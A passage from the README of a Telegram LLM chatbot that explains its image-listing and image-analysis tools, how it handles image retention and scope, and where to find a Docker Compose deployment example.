`list_recent_images` (local listing of image-bearing messages by `message_id`) and `analyze_image` (a fresh recognition
of one retained image under the model's own focused prompt — e.g. "read the error text in the screenshot"). This works
with both back-ends and never requires the conversational model to accept images.

Image originals are **not stored locally**: the bot keeps only the bounded Telegram `file_id` reference inside the
ephemeral in-memory history and re-fetches bytes from Telegram on demand. An image leaves scope when its message is
trimmed from history or the process restarts — requests for it then fail predictably. A prompt-specific analysis is
never cached and never replaces the baseline description; each `analyze_image` call is one paid recognition request
(the MiniMax route reports no token usage for it). Resolution is scoped to the current chat/topic, the current message,
and its reply chain only.

### Docker Compose

An example Compose-based deployment is maintained in the existing stack repository:

https://git.skobk.in/skobkin/docker-stacks/src/branch/master/telegram-llm-bot

The remote history backend needs a second service for `historyd`; the [External history daemon](docs/external_history.md#deployment) guide shows the relevant Compose keys.
